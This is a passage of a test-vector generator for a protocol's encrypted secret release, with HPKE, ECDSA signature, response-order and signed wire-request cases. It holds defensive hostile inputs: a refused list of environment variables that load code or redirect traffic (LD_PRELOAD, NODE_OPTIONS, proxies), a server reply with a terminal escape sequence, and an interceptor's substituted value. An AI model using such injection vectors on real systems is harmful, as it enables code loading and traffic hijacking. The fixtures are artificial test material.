    const back = await hpke.openBase(rcpt.sk, enc, info, aad, ct);
    check(`hpke-release ${m.name}: open round-trips`, hex(back) === hex(pt));
    values.push({ mapping: m, ikmE: hex(ikmE), aadHex: hex(aad), plaintextText: plaintexts[m.name], plaintextHex: hex(pt), encHex: hex(enc), ctHex: hex(ct), enc: b64url(enc), ct: b64url(ct) });
  }
  const [va, vb] = values;
  const otherR = await hpke.deriveKeyPair(await labelBytes("papers-please pp TEST HPKE other recipient ikmR"));
  const wrongInfo = pp.releaseInfo(k1.deviceId, APPROVAL_ID_2, requestDigest);
  const wrongInfoDevice = pp.releaseInfo(keys[1].deviceId, approvalId, requestDigest);
  const wrongInfoDigest = pp.releaseInfo(k1.deviceId, approvalId, "0".repeat(64));
  const aadOtherRef = pp.valueAad({ ...va.mapping, ref: "cf-staging" });
  const aadOtherField = pp.valueAad({ ...va.mapping, field: "credential-2" });
  const versioned = { ...va.mapping, version: "3" };
  const aadVersion = pp.valueAad(versioned);
  const sealedV = await hpke.sealBase(rcpt.pk, info, aadVersion, utf8(va.plaintextText), await labelBytes("papers-please pp TEST HPKE ikmE versioned"));
  const flip = (h) => {
    const b = fromHex(h);
    b[b.length - 1] ^= 1;
    return hex(b);
  };
  const opens = [
    { name: "value A opens", skR: "recipient", infoHex: hex(info), aadHex: va.aadHex, encHex: va.encHex, ctHex: va.ctHex, expect: { ok: true, plaintextHex: va.plaintextHex } },
    { name: "value B opens", skR: "recipient", infoHex: hex(info), aadHex: vb.aadHex, encHex: vb.encHex, ctHex: vb.ctHex, expect: { ok: true, plaintextHex: vb.plaintextHex } },
    { name: "wrong aad (B's aad on A's ciphertext)", skR: "recipient", infoHex: hex(info), aadHex: vb.aadHex, encHex: va.encHex, ctHex: va.ctHex, expect: { ok: false } },
    { name: "wrong info (another approvalId)", skR: "recipient", infoHex: hex(wrongInfo), aadHex: va.aadHex, encHex: va.encHex, ctHex: va.ctHex, expect: { ok: false } },
    { name: "wrong recipient key", skR: "other", infoHex: hex(info), aadHex: va.aadHex, encHex: va.encHex, ctHex: va.ctHex, expect: { ok: false } },
    { name: "last tag bit flipped", skR: "recipient", infoHex: hex(info), aadHex: va.aadHex, encHex: va.encHex, ctHex: flip(va.ctHex), expect: { ok: false } },
    { name: "ciphertext shorter than the tag", skR: "recipient", infoHex: hex(info), aadHex: va.aadHex, encHex: va.encHex, ctHex: va.ctHex.slice(0, 30), expect: { ok: false } },
    { name: "enc not on the curve", skR: "recipient", infoHex: hex(info), aadHex: va.aadHex, encHex: "04" + "00".repeat(64), ctHex: va.ctHex, expect: { ok: false } },
    { name: "wrong info (another deviceId)", skR: "recipient", infoHex: hex(wrongInfoDevice), aadHex: va.aadHex, encHex: va.encHex, ctHex: va.ctHex, expect: { ok: false } },
    { name: "wrong info (another requestDigest)", skR: "recipient", infoHex: hex(wrongInfoDigest), aadHex: va.aadHex, encHex: va.encHex, ctHex: va.ctHex, expect: { ok: false } },
    { name: "aad differing only in ref (same name)", skR: "recipient", infoHex: hex(info), aadHex: hex(aadOtherRef), encHex: va.encHex, ctHex: va.ctHex, expect: { ok: false } },
    { name: "aad differing only in field (same name)", skR: "recipient", infoHex: hex(info), aadHex: hex(aadOtherField), encHex: va.encHex, ctHex: va.ctHex, expect: { ok: false } },
    { name: "aad with a version opens with that aad", skR: "recipient", infoHex: hex(info), aadHex: hex(aadVersion), encHex: hex(sealedV.enc), ctHex: hex(sealedV.ct), expect: { ok: true, plaintextHex: va.plaintextHex } },
    { name: "a version-sealed value does not open without the version", skR: "recipient", infoHex: hex(info), aadHex: va.aadHex, encHex: hex(sealedV.enc), ctHex: hex(sealedV.ct), expect: { ok: false } },
  ];
  check("hpke-release: the version aad ends with OPT(version) ‖ LP(field)", hex(aadVersion).endsWith(hex(concat(opt("3"), lp(va.mapping.field)))));
  for (const o of opens) {
    const sk = o.skR === "recipient" ? rcpt.sk : otherR.sk;
    let got;
    try {
      got = { ok: true, plaintextHex: hex(await hpke.openBase(sk, fromHex(o.encHex), fromHex(o.infoHex), fromHex(o.aadHex), fromHex(o.ctHex))) };
    } catch {
      got = { ok: false };
    }
    check(`hpke-release open "${o.name}"`, JSON.stringify(got) === JSON.stringify(o.expect));
  }

  // Whole-response checks (PROTOCOL.md §11.4).
  async function sealFor(m, text, label) {
    const ikmE = await labelBytes(`papers-please pp TEST HPKE ikmE ${label}`);
    const { enc, ct } = await hpke.sealBase(rcpt.pk, info, pp.valueAad(m), typeof text === "string" ? utf8(text) : text, ikmE);
    return { name: m.name, enc: b64url(enc), ct: b64url(ct) };
  }
  const A = { name: va.mapping.name, enc: va.enc, ct: va.ct };
  const B = { name: vb.mapping.name, enc: vb.enc, ct: vb.ct };
  const responses = [
    ["both values, in mapping order", [A, B], { ok: true, names: [A.name, B.name].sort() }],
    ["both values, reversed order", [B, A], { ok: true, names: [A.name, B.name].sort() }],
    ["missing a name", [A], { ok: false, code: "name_set_mismatch" }],
    ["an extra name", [A, B, { ...A, name: "EXTRA" }], { ok: false, code: "name_set_mismatch" }],
    ["a duplicate name", [A, B, A], { ok: false, code: "duplicate_name" }],
    ["values swapped between names", [{ ...A, name: B.name }, { ...B, name: A.name }], { ok: false, code: "open_failed" }],
    ["enc that is not base64url", [{ ...A, enc: A.enc + "=" }, B], { ok: false, code: "open_failed" }],
    ["a value of 7 bytes (ct is 23 bytes: refused by size before opening)", [await sealFor(va.mapping, "1234567", "short"), B], { ok: false, code: "open_failed" }],
    ["a value of exactly 8 bytes", [await sealFor(va.mapping, "12345678", "eight"), B], { ok: true, names: [A.name, B.name].sort() }],
    ["a value containing NUL", [await sealFor(va.mapping, "abcd\u0000efgh", "nul"), B], { ok: false, code: "contains_nul" }],
    ["a value of 32768 bytes", [await sealFor(va.mapping, "v".repeat(32768), "max"), B], { ok: true, names: [A.name, B.name].sort() }],
    ["a value of 32769 bytes (ct is 32 785 bytes: refused by size before opening)", [await sealFor(va.mapping, "v".repeat(32769), "toolong"), B], { ok: false, code: "open_failed" }],
    ["enc of 64 bytes", [{ ...A, enc: b64url(fromB64url(A.enc).subarray(0, 64)) }, B], { ok: false, code: "open_failed" }],
    ["enc of 66 bytes", [{ ...A, enc: b64url(concat(fromB64url(A.enc), Uint8Array.of(0))) }, B], { ok: false, code: "open_failed" }],
    ["ct of 23 bytes", [{ ...A, ct: b64url(fromB64url(A.ct).subarray(0, 23)) }, B], { ok: false, code: "open_failed" }],
    ["ct of 24 bytes (8-byte minimum plus tag, but forged)", [{ ...A, ct: b64url(fromB64url(A.ct).subarray(0, 24)) }, B], { ok: false, code: "open_failed" }],
  ];
  const responseCases = [];
  // Every response is signed by the server key over the values it carries (§11.5), so each case
  // reaches the check it is about; a response whose values do not decode carries the genuine
  // signature (it is refused by size or encoding, check 3, before the signature is looked at).
  const genuine = await signRelease(server, info, [A, B]);
  for (const [name, vals, expect] of responses) {
    const signed = decodeValues(vals) ? await signRelease(server, info, vals) : genuine;
    opensAttempted = 0;
    const got = await checkRelease(env, vals, rcpt.sk, info, server.publicKey, signed.serverSignature);
    if (/^(enc of|ct of 23|a value of 32769|a value of 7 bytes)/.test(name)) check(`hpke-release response "${name}": refused before any open`, opensAttempted === 0);
    check(`hpke-release response "${name}" gives ${JSON.stringify(expect)}`, JSON.stringify(got) === JSON.stringify(expect));
    responseCases.push({ name, values: vals, serverSignature: signed.serverSignature, signedMessageHex: hex(signed.message), expect });
  }
  return {
    ...header(
      "PROTOCOL.md §11",
      "Release encryption for the main scenario: info and aad bytes, one single-shot HPKE seal per value with a derived ephemeral key (ikmE, RFC 9180 §7.1.3 DeriveKeyPair, as the RFC's own vectors do; real senders use a random ephemeral key), single opens that must fail, and whole-response checks. Every response carries serverSignature, the test server key's signature (§11.5) over signedMessageHex; the signature-specific cases are in release-signature.json.",
      {
        suite: { mode: 0, kem_id: hpke.KEM_ID, kdf_id: hpke.KDF_ID, aead_id: hpke.AEAD_ID },
        recipient: { label: TEST_KEY_LABEL, ikmR: hex(rcpt.ikmR), skR: hex(rcpt.skBytes), pkR: hex(rcpt.pk), pkRBase64url: b64url(rcpt.pk) },
        otherRecipient: { label: TEST_KEY_LABEL, skR: hex(otherR.skBytes), pkR: hex(otherR.pk) },
        deviceId: k1.deviceId,
        approvalId,
        requestDigest,
        infoHex: hex(info),
        releaseCodesInCheckOrder: ["duplicate_name", "name_set_mismatch", "open_failed", "bad_server_signature", "open_failed", "too_short", "too_long", "contains_nul"],
        serverKey: { id: server.id, publicKey: hex(server.publicKey), serverKeyId: server.serverKeyId, see: "release-signature.json" },
        sizeLimits: { enc: 65, ctMin: 24, ctMax: 32784 },
      },
    ),
    mapping: env,
    values,
    opens,
    responses: responseCases,
  };
}

let opensAttempted = 0;

// ---------------------------------------------------------------- release-signature.json

async function releaseSignatureCases(keys, rcpt, scenario, server, otherServer, release) {
  const k1 = keys[0];
  const env = scenario.env;
  const info = pp.releaseInfo(k1.deviceId, release.approvalId, scenario.requestDigest);
  const [va, vb] = release.values;
  const A = { name: va.mapping.name, enc: va.enc, ct: va.ct };
  const B = { name: vb.mapping.name, enc: vb.enc, ct: vb.ct };
  check("release-signature: response order differs from name order", pp.byNameBytes(A, B) > 0);
  const genuine = await signRelease(server, info, [A, B]);
  const message = genuine.message;
  const sigBytes = genuine.sigBytes;
  const otherS = p256.highS(sigBytes);
  const sIsLow = p256.isLowS(sigBytes);
  const n = p256.intToBytes(p256.N);
  const zero = new Uint8Array(32);
  const flipped = (b, at) => {
    const c = Uint8Array.from(b);
    c[at] ^= 1;
    return c;
  };
  // The message bytes, composed here independently of pp.releaseSignatureMessage.
  const sorted = [B, A];
  const composed = concat(
    lp("papers-please-pp-release-sig-v1"),
    lp(info),
    u32(2),
    ...sorted.flatMap((v) => [lp(v.name), lp(fromB64url(v.enc)), lp(fromB64url(v.ct))]),
  );
  check("release-signature: the message composed independently agrees with the library", hex(composed) === hex(message));
  const responseOrderMessage = concat(lp(pp.RELEASE_SIG_DOMAIN), lp(info), u32(2), ...[A, B].flatMap((v) => [lp(v.name), lp(fromB64url(v.enc)), lp(fromB64url(v.ct))]));
  const otherInfo = pp.releaseInfo(k1.deviceId, APPROVAL_ID_2, scenario.requestDigest);
  // n = 0 (review R2-7): well defined (no value parts after U32(0)) and pinned for the server's
  // encoder; a client never accepts it, because every mapping has 1 to 25 names (check 2).
  const empty = await signRelease(server, info, []);
  check("release-signature: the empty message is LP(domain) ‖ LP(info) ‖ U32(0)", hex(empty.message) === hex(concat(lp(pp.RELEASE_SIG_DOMAIN), lp(info), u32(0))));

  // Byte-level verification (pp-sign's verify_server_signature).
  const signatures = [
    ["the server's signature (S as computed)", server.publicKey, message, sigBytes, true],
    ["the same signature in the other S form", server.publicKey, message, otherS, true],
    ["another server key", otherServer.publicKey, message, sigBytes, false],
    ["a device key (test-key-1)", k1.publicKey, message, sigBytes, false],
    ["one bit of the message flipped", server.publicKey, flipped(message, message.length - 1), sigBytes, false],
    ["the message with another approval's info", server.publicKey, pp.releaseSignatureMessage(otherInfo, decodeValues([A, B])), sigBytes, false],
    ["the message with the values in response order", server.publicKey, responseOrderMessage, sigBytes, false],
    ["one bit of r flipped", server.publicKey, message, flipped(sigBytes, 5), false],
    ["one bit of s flipped", server.publicKey, message, flipped(sigBytes, 40), false],
    ["r = 0", server.publicKey, message, concat(zero, sigBytes.subarray(32)), false],
    ["s = 0", server.publicKey, message, concat(sigBytes.subarray(0, 32), zero), false],
    ["r = n", server.publicKey, message, concat(n, sigBytes.subarray(32)), false],
    ["s = n", server.publicKey, message, concat(sigBytes.subarray(0, 32), n), false],
    ["63 bytes", server.publicKey, message, sigBytes.subarray(0, 63), false],
    ["65 bytes", server.publicKey, message, concat(sigBytes, Uint8Array.of(0)), false],
    ["empty", server.publicKey, message, new Uint8Array(0), false],
    ["an empty value set (n = 0), signed", server.publicKey, empty.message, empty.sigBytes, true],
  ].map(([name, pub, msg, sg, valid]) => ({ name, publicKey: hex(pub), messageHex: hex(msg), signatureHex: hex(sg), valid }));
  for (const c of signatures) {
    const got = await clientVerifiesServerSignature(fromHex(c.publicKey), fromHex(c.messageHex), b64url(fromHex(c.signatureHex)));
    check(`release-signature "${c.name}" verdict`, got === c.valid);
  }

  // Text-level: serverSignature as the response carries it, against the genuine message.
  const text = genuine.serverSignature;
  const lastChar = text[text.length - 1];
  const alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
  // 64 bytes leave 4 unused bits in the last character; setting one makes it non-canonical.
  const nonCanonical = text.slice(0, -1) + alphabet[alphabet.indexOf(lastChar) | 1];
  const encodings = [
    ["canonical base64url of 64 bytes", text, true],
    ["the other S form", b64url(otherS), true],
    ["padded", text + "==", false],
    ["85 characters", text.slice(0, 85), false],
    ["87 characters", text + "A", false],
    ["non-canonical trailing bits", nonCanonical, false],
    ["standard base64 alphabet character", "+" + text.slice(1), false],
    ["empty string", "", false],
    ["absent (null)", null, false],
  ].map(([name, serverSignature, valid]) => ({ name, serverSignature, valid }));
  for (const c of encodings) {
    check(`release-signature encoding "${c.name}" verdict`, (await clientVerifiesServerSignature(server.publicKey, message, c.serverSignature)) === c.valid);
  }
  check("release-signature: the non-canonical case is not the genuine text", nonCanonical !== text);

  // Whole responses for the hpke-release.json recipient and mapping (§11.4 order).
  const interceptorValue = await hpke.sealBase(rcpt.pk, info, pp.valueAad(va.mapping), utf8("ATTACKER-chosen-token-0000000000"), await labelBytes("papers-please pp TEST HPKE ikmE interceptor"));
  const substituted = { name: A.name, enc: b64url(interceptorValue.enc), ct: b64url(interceptorValue.ct) };
  const otherApproval = [];
  for (const m of env) {
    const sealed = await hpke.sealBase(rcpt.pk, otherInfo, pp.valueAad(m), utf8("TEST-value-of-another-approval-0"), await labelBytes(`papers-please pp TEST HPKE ikmE other approval ${m.name}`));
    otherApproval.push({ name: m.name, enc: b64url(sealed.enc), ct: b64url(sealed.ct) });
  }
  const otherApprovalSig = await signRelease(server, otherInfo, otherApproval);
  const byOtherKey = await signRelease(otherServer, info, [substituted, B]);
  const responseOrderSig = await p256.signDeterministic(server.d, responseOrderMessage);
  const oneValueSig = await signRelease(server, info, [A]);
  const ok = { ok: true, names: [A.name, B.name].sort() };
  const bad = { ok: false, code: "bad_server_signature" };
  const responses = [
    ["genuine values, signed by the pinned key", [A, B], text, ok],
    ["genuine values in name order (the message does not depend on response order)", [B, A], text, ok],
    ["genuine values, signature in the other S form", [A, B], b64url(otherS), ok],
    ["a value substituted by an interceptor (opens: sealed to recipientKey with the right info and aad), genuine signature", [substituted, B], text, bad],
    ["a substituted value signed by another key", [substituted, B], byOtherKey.serverSignature, bad],
    ["no serverSignature", [A, B], null, bad],
    ["serverSignature with one bit flipped", [A, B], b64url(flipped(sigBytes, 40)), bad],
    ["values and signature of another approval (they would not open either)", otherApproval, otherApprovalSig.serverSignature, bad],
    ["signature over the values in response order, not name order", [A, B], b64url(responseOrderSig.lowS), bad],
    ["signature over one value only", [A, B], oneValueSig.serverSignature, bad],
    ["padded serverSignature", [A, B], text + "==", bad],
    ["a duplicate name and no signature (check 1 comes first)", [A, B, A], null, { ok: false, code: "duplicate_name" }],
    ["a missing name and no signature (check 2 comes first)", [A], null, { ok: false, code: "name_set_mismatch" }],
    ["enc of 64 bytes and no signature (check 3 comes first)", [{ ...A, enc: b64url(fromB64url(A.enc).subarray(0, 64)) }, B], null, { ok: false, code: "open_failed" }],
    ["a validly signed empty value set (n = 0; check 2 refuses it: every mapping has 1 to 25 names)", [], empty.serverSignature, { ok: false, code: "name_set_mismatch" }],
  ];
  const responseCases = [];
  for (const [name, vals, serverSignature, expect] of responses) {
    opensAttempted = 0;
    const got = await checkRelease(env, vals, rcpt.sk, info, server.publicKey, serverSignature);
    check(`release-signature response "${name}" gives ${JSON.stringify(expect)}`, JSON.stringify(got) === JSON.stringify(expect));
    if (!expect.ok) check(`release-signature response "${name}": refused before any open`, opensAttempted === 0);
    responseCases.push({ name, values: vals, serverSignature, expect });
  }
  // The residual this closes: the interceptor's value opens when the signature is not checked.
  const pt = await hpke.openBase(rcpt.sk, interceptorValue.enc, info, pp.valueAad(va.mapping), interceptorValue.ct);
  check("release-signature: the substituted value would open without the signature check", textOrNull(pt) === "ATTACKER-chosen-token-0000000000");

  // WebCrypto, as a Worker signs: a randomised signature over the same message verifies under the
  // client's rule, in both S forms (not written to the file: it differs on every run).
  const { priv } = await p256.webcryptoKeys(server.d, "ecdsa");
  for (let i = 0; i < 8; i++) {
    const wc = new Uint8Array(await crypto.subtle.sign({ name: "ECDSA", hash: "SHA-256" }, priv, message));
    check("WebCrypto's ECDSA P-256 signature is 64 bytes (IEEE P1363)", wc.length === 64);
    check("a WebCrypto signature passes the client's rule", await clientVerifiesServerSignature(server.publicKey, message, b64url(wc)));
    check("a WebCrypto signature in the other S form passes the client's rule", await clientVerifiesServerSignature(server.publicKey, message, b64url(p256.highS(wc))));
  }

  return {
    ...header(
      "PROTOCOL.md §11.5, §11.4 check 4, §13.4",
      "The server's ECDSA P-256 / SHA-256 signature over a release response (card G1, plan E5): the test server key that pp pins at enrolment, the signed message for the main scenario of hpke-release.json, byte-level verification cases (pp-sign), serverSignature encodings, and whole responses checked in the §11.4 order with the hpke-release.json recipient. Signatures use the RFC 6979 nonce with S left as computed; a server signing with WebCrypto produces different, equally valid bytes, in either S form.",
      {
        domain: pp.RELEASE_SIG_DOMAIN,
        serverKey: serverKeyJson(server),
        otherServerKey: serverKeyJson(otherServer),
        deviceId: k1.deviceId,
        approvalId: release.approvalId,
        requestDigest: scenario.requestDigest,
        infoHex: hex(info),
      },
    ),
    release: {
      valuesInNameOrder: sorted,
      messageHex: hex(message),
      serverSignature: text,
      signatureHex: hex(sigBytes),
      sIsLow,
    },
    signatures,
    encodings,
    responses: responseCases,
  };
}


/**
 * PROTOCOL.md §11.4, in order: duplicates, name set, sizes, the server signature (before any open),
 * then per value in name order: open, length, NUL.
 */
async function checkRelease(env, values, skR, info, serverPub, serverSignature) {
  const names = values.map((v) => v.name);
  if (new Set(names).size !== names.length) return { ok: false, code: "duplicate_name" };
  const want = env.map((m) => m.name).sort();
  if (JSON.stringify([...names].sort()) !== JSON.stringify(want)) return { ok: false, code: "name_set_mismatch" };
  const byName = Object.fromEntries(values.map((v) => [v.name, v]));
  for (const v of values) {
    let enc, ct;
    try {
      enc = fromB64url(v.enc);
      ct = fromB64url(v.ct);
    } catch {
      return { ok: false, code: "open_failed" };
    }
    if (enc.length !== 65 || ct.length < 24 || ct.length > 32784) return { ok: false, code: "open_failed" };
  }
  if (!(await clientVerifiesServerSignature(serverPub, pp.releaseSignatureMessage(info, decodeValues(values)), serverSignature))) {
    return { ok: false, code: "bad_server_signature" };
  }
  const opened = [];
  for (const m of [...env].sort(pp.byNameBytes)) {
    const v = byName[m.name];
    let pt;
    try {
      opensAttempted++;
      pt = await hpke.openBase(skR, fromB64url(v.enc), info, pp.valueAad(m), fromB64url(v.ct));
    } catch {
      return { ok: false, code: "open_failed" };
    }
    if (pt.length < 8) return { ok: false, code: "too_short" };
    if (pt.length > 32768) return { ok: false, code: "too_long" };
    if (pt.includes(0)) return { ok: false, code: "contains_nul" };
    opened.push(m.name);
  }
  return { ok: true, names: opened.sort() };
}

// ---------------------------------------------------------------- child-env.json

function childEnvCases() {
  const names = [
    ["AWS_REGION", "ok"],
    ["CI", "ok"],
    ["none", "ok"],
    ["HOME", "usage"],
    ["PATH", "usage"],
    ["LC_ALL", "usage"],
    ["TMPDIR", "usage"],
    ["CLOUDFLARE_API_TOKEN", "usage", "mapped in .pp.env"],
    ["1BAD", "usage"],
    ["LD_PRELOAD", "refused"],
    ["DYLD_INSERT_LIBRARIES", "refused"],
    ["NODE_OPTIONS", "refused"],
    ["npm_config_userconfig", "refused"],
    ["PYTHONSTARTUP", "refused"],
    ["GIT_SSH_COMMAND", "refused"],
    ["LUA_PATH_5_4", "refused"],
    ["HTTPS_PROXY", "refused"],
    ["https_proxy", "refused"],
    ["HTTP_PROXY", "refused"],
    ["http_proxy", "refused"],
    ["ALL_PROXY", "refused"],
    ["all_proxy", "refused"],
    ["NO_PROXY", "refused"],
    ["no_proxy", "refused"],
    ["SSL_CERT_FILE", "refused"],
    ["SSL_CERT_DIR", "refused"],
    ["NODE_EXTRA_CA_CERTS", "refused"],
    ["REQUESTS_CA_BUNDLE", "refused"],
    ["CURL_CA_BUNDLE", "refused"],
    ["EDITOR", "refused"],
    ["VISUAL", "refused"],
    ["PAGER", "refused"],
    ["XDG_CONFIG_HOME", "refused"],
    ["TERMINFO", "refused"],
    ["PP_CONFIG_DIR", "refused"],
    ["LDFLAGS", "ok", "prefix LD_ needs the underscore"],
    ["NODE_ENV", "ok"],
  ];
  const mapped = ["CLOUDFLARE_API_TOKEN"];
  const passCases = names.map(([name, want, note]) => {
    const got = pp.passEnvVerdict(name, mapped);
    check(`child-env --pass-env=${name} is ${want}`, got === want);
    return { name, expect: want, exit: { ok: null, usage: 64, refused: 65 }[want], ...(note ? { note } : {}) };
  });
  const paths = [
    ["/Users/v/code/pp/node_modules/.bin/wrangler", "macos"],
    ["/usr/bin/make", "linux"],
    ["/home/v/code/./node_modules/.bin/wrangler", "linux"],
    ["/home/v/my tools/run", "linux"],
    ["/opt/x/bin/tool", "other"],
    ["/home/v/a:b/tool", "linux"],
  ];
  const pathCases = paths.map(([program, os]) => ({ program, os, expect: pp.childPath(program, os) }));
  check("child-env: a program directory containing : is left out", pathCases[5].expect === "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin");
  check("child-env: Linux PATH", pathCases[1].expect === "/usr/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin");
  check(
    "child-env: macOS PATH",
    pathCases[0].expect === "/Users/v/code/pp/node_modules/.bin:/opt/homebrew/bin:/opt/homebrew/sbin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",
  );
  return {
    ...header(
      "PROTOCOL.md §14.1",
      "passEnv: a --pass-env name (with CLOUDFLARE_API_TOKEN mapped in .pp.env) to ok, usage (exit 64) or refused (exit 65; can load code or redirect traffic). childPath: the bound program and the OS family to the child's PATH, which pp's own PATH never influences.",
      { mappedNames: mapped },
    ),
    passEnv: passCases,
    childPath: pathCases,
  };
}

// ---------------------------------------------------------------- session-ref.json, approval-ref.json

async function sessionRefCases(keys, rcpt) {
  const cases = [];
  for (const [name, k, r] of [
    ["test key 1 with the test recipient", keys[0], rcpt.pk],
    ["test key 2 with the test recipient", keys[1], rcpt.pk],
    ["test key 1 with test key 2's point as recipient", keys[0], keys[1].publicKey],
  ]) {
    const bytes = concat(lp(pp.SESSION_DOMAIN), lp(k.deviceId), lp(r));
    cases.push({ name, deviceId: k.deviceId, recipientKey: b64url(r), canonicalHex: hex(bytes), sessionRef: await pp.sessionRef(k.deviceId, r) });
  }
  return {
    ...header("PROTOCOL.md §12", "sessionRef = hex(SHA-256(LP(domain) ‖ LP(deviceId) ‖ LP(recipientKey bytes)))[0..16].", { domain: pp.SESSION_DOMAIN }),
    cases,
  };
}

async function approvalRefCases() {
  const ids = [APPROVAL_ID, APPROVAL_ID_2, "", "é"];
  const cases = [];
  for (const id of ids) cases.push({ approvalId: id, approvalRef: await approvalRef(id) });
  return {
    ...header("PROTOCOL.md §14.2", "approvalRef(approvalId) = hex(SHA-256(UTF-8 id))[0..12], computed by packages/contract/src/approval-ref.ts. pp prints this, never the full id."),
    cases,
  };
}

// ---------------------------------------------------------------- wire/*.json

async function wireFiles(keys, rcpt, main, displayMain, release, signing, v3) {
  const k1 = keys[0];
  let counter = 0;
  async function signed(path, body, key = k1) {
    const bodyText = JSON.stringify(body);
    const bytes = utf8(bodyText);
    const nonceValue = b64url(await labelBytes(`papers-please pp TEST wire nonce ${path} ${counter++}`, 16));
    const cd = await sig.contentDigest(bytes);
    const params = sig.signatureParams({ created: NOW, nonce: nonceValue, keyid: key.deviceId });
    const base = sig.signatureBase(sig.componentValues({ method: "POST", authority: AUTHORITY, path, contentDigest: cd }), params);
    const s = await sig.sign(key.d, base);
    const r = await sig.verify(
      { method: "POST", authority: AUTHORITY, path, query: null, headers: { "content-digest": cd, "signature-input": `pp=${params}`, signature: `pp=:${b64(s)}:` }, body: bytes },
      NOW,
      (kid) => (kid === key.deviceId ? key.publicKey : null),
      () => false,
    );
    check(`wire ${path}: request verifies`, r.ok);
    return {
      method: "POST",
      url: `https://${AUTHORITY}${path}`,
      headers: {
        "content-type": "application/json",
        "content-digest": cd,
        "signature-input": `pp=${params}`,
        signature: `pp=:${b64(s)}:`,
      },
      body,
      bodyText,
    };
  }
  const file = (endpoint, description, request, responses, negativeRequests = []) => ({
    ...header("PROTOCOL.md §13", description, {
      endpoint,
      signedBy: request.headers?.signature ? keys.find((k) => request.headers["signature-input"].includes(k.deviceId)).id : null,
      now: NOW,
    }),
    request,
    responses,
    ...(negativeRequests.length ? { negativeRequests } : {}),
  });
  // A response, optionally with what the client must do with it ("client exits 71", fix 6).
  const resp = (name, httpStatus, body, client) => ({ name, httpStatus, body, ...(client ? { client } : {}) });
  const clientRefuses = (rule) => ({ exit: 71, rule });
  // A request the server must refuse, with the rule (PROTOCOL.md section) and its answer.
  const neg = (name, request, rule, httpStatus, body, state) => ({ name, ...(state ? { state } : {}), request, rule, server: { httpStatus, body } });
  const expiresAt = "2026-11-24T09:05:00Z";
  const files = {};

  const helloBody = {};
  const helloText = JSON.stringify(helloBody);
  files["wire/hello.json"] = file(
    "hello",
    "Unsigned (PROTOCOL.md §13.2). Versions and features only.",
    { method: "POST", url: `https://${AUTHORITY}${BASE_PATH}hello`, headers: { "content-type": "application/json" }, body: helloBody, bodyText: helloText },
    [
      resp("ok", 200, { contract: 3, minContract: 1, features: ["pp-v1"] }),
      resp(
        "a server before revision 3: pp run needs contract 3 or later for its intent",
        200,
        { contract: 2, minContract: 1, features: ["pp-v1"] },
        { exit: 69, rule: "§13.2 pp run sends an intent only to a server whose contract is 3 or later" },
      ),
    ],
  );

  // Enrolment: signed by the new key itself (test key 3 plays the new device).
  const k2 = keys[1];
  const k3 = keys[2];
  const enrolBody = { publicKey: b64url(k3.publicKey), name: "build-box", assurance: "software", platform: "linux" };
  files["wire/enrol.json"] = file(
    "enrol",
    "Signed by the key being enrolled; keyid must equal deviceId(publicKey).",
    await signed(BASE_PATH + "enrol", enrolBody, k3),
    [
      resp("pending", 200, { status: "pending", userCode: "K7MX2PQR", expiresAt: "2026-11-24T09:10:00Z", pollAfterSeconds: 5 }),
      resp("repeat while pending: a new code, the old one invalid", 200, { status: "pending", userCode: "W3NB8XTZ", expiresAt: "2026-11-24T09:11:00Z", pollAfterSeconds: 5 }),
      resp("key already enrolled", 200, { status: "refused", code: "policy" }),
      resp("rate_limited", 200, { status: "rate_limited", retryAfterSeconds: 60 }),
      resp("refused", 200, { status: "refused", code: "invalid_request" }),
      resp("hostile: userCode with ESC", 200, { status: "pending", userCode: "K7MX\u001b[2J", expiresAt: "2026-11-24T09:10:00Z", pollAfterSeconds: 5 }, clientRefuses("§13.3 userCode grammar")),
      resp("hostile: userCode in lower case", 200, { status: "pending", userCode: "k7mx2pqr", expiresAt: "2026-11-24T09:10:00Z", pollAfterSeconds: 5 }, clientRefuses("§13.3 userCode grammar")),
      resp("hostile: userCode of 9 characters", 200, { status: "pending", userCode: "K7MX2PQRS", expiresAt: "2026-11-24T09:10:00Z", pollAfterSeconds: 5 }, clientRefuses("§13.3 userCode grammar")),
      resp("hostile: zero pollAfterSeconds", 200, { status: "pending", userCode: "K7MX2PQR", expiresAt: "2026-11-24T09:10:00Z", pollAfterSeconds: 0 }, clientRefuses("§13.3 pollAfterSeconds is an integer from 1 (then capped at 60)")),
    ],
    [
      neg(
        "keyid is not deviceId(publicKey): signed by another key",
        await signed(BASE_PATH + "enrol", enrolBody, k2),
        "§13.3 proof of possession",
        401,
        { error: "unauthorized", reason: "invalid_signature" },
      ),
    ],
  );
  files["wire/enrol-status.json"] = file(
    "enrol/status",
    "Signed by the pending key. A key that is neither pending nor enrolled gets HTTP 401 unknown_device. The enrolled answer carries the server's release-signing key (serverKey, serverKeyId = pps_ ‖ base64url(SHA-256(point))), which pp pins in config.json (card G1).",
    await signed(BASE_PATH + "enrol/status", {}, k3),
    [
      resp("pending", 200, { status: "pending" }),
      resp("enrolled (carries the server's release-signing key, which pp pins)", 200, { status: "enrolled", serverKey: b64url(release.server.publicKey), serverKeyId: release.server.serverKeyId }),
      resp("hostile: enrolled without serverKey", 200, { status: "enrolled" }, clientRefuses("§13.4 serverKey")),
      resp("hostile: enrolled, serverKey not on the curve", 200, { status: "enrolled", serverKey: b64url(concat(Uint8Array.of(4), new Uint8Array(64))), serverKeyId: release.server.serverKeyId }, clientRefuses("§13.4 serverKey")),
      resp("hostile: enrolled, serverKey compressed (33 bytes)", 200, { status: "enrolled", serverKey: b64url(concat(Uint8Array.of(2 + (release.server.publicKey[64] & 1)), release.server.publicKey.subarray(1, 33))), serverKeyId: release.server.serverKeyId }, clientRefuses("§13.4 serverKey")),
      resp("hostile: enrolled, serverKeyId of another key", 200, { status: "enrolled", serverKey: b64url(release.server.publicKey), serverKeyId: await pp.serverKeyId(k1.publicKey) }, clientRefuses("§13.4 serverKeyId")),
      resp("hostile: enrolled without serverKeyId", 200, { status: "enrolled", serverKey: b64url(release.server.publicKey) }, clientRefuses("§13.4 serverKeyId")),
      resp("expired (pending record past expiresAt, not yet purged)", 200, { status: "expired" }),
      resp("neither pending nor enrolled (or purged)", 401, { error: "unauthorized", reason: "unknown_device" }),
    ],
  );
  const policyBinding = { ...main.binding, passEnv: ["NODE_OPTIONS"] };
